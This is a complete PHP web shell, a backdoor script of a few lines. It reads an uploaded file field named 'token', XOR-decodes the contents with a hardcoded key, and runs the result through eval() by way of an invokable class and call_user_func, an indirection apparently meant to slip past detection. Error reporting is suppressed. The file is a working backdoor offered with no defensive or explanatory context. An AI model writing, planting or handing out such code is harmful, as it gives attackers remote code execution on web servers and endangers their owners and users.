<?php
@error_reporting(1);
$key="2d95078c200096fe";
$post=file_get_contents($_FILES['token']['tmp_name']);
for($i=0;$i<strlen($post);$i++) {
    $post[$i] = $post[$i]^$key[$i+1&15];
}
class C{public function __invoke($p) {eval($p."");}}
@call_user_func(new C(),$post);
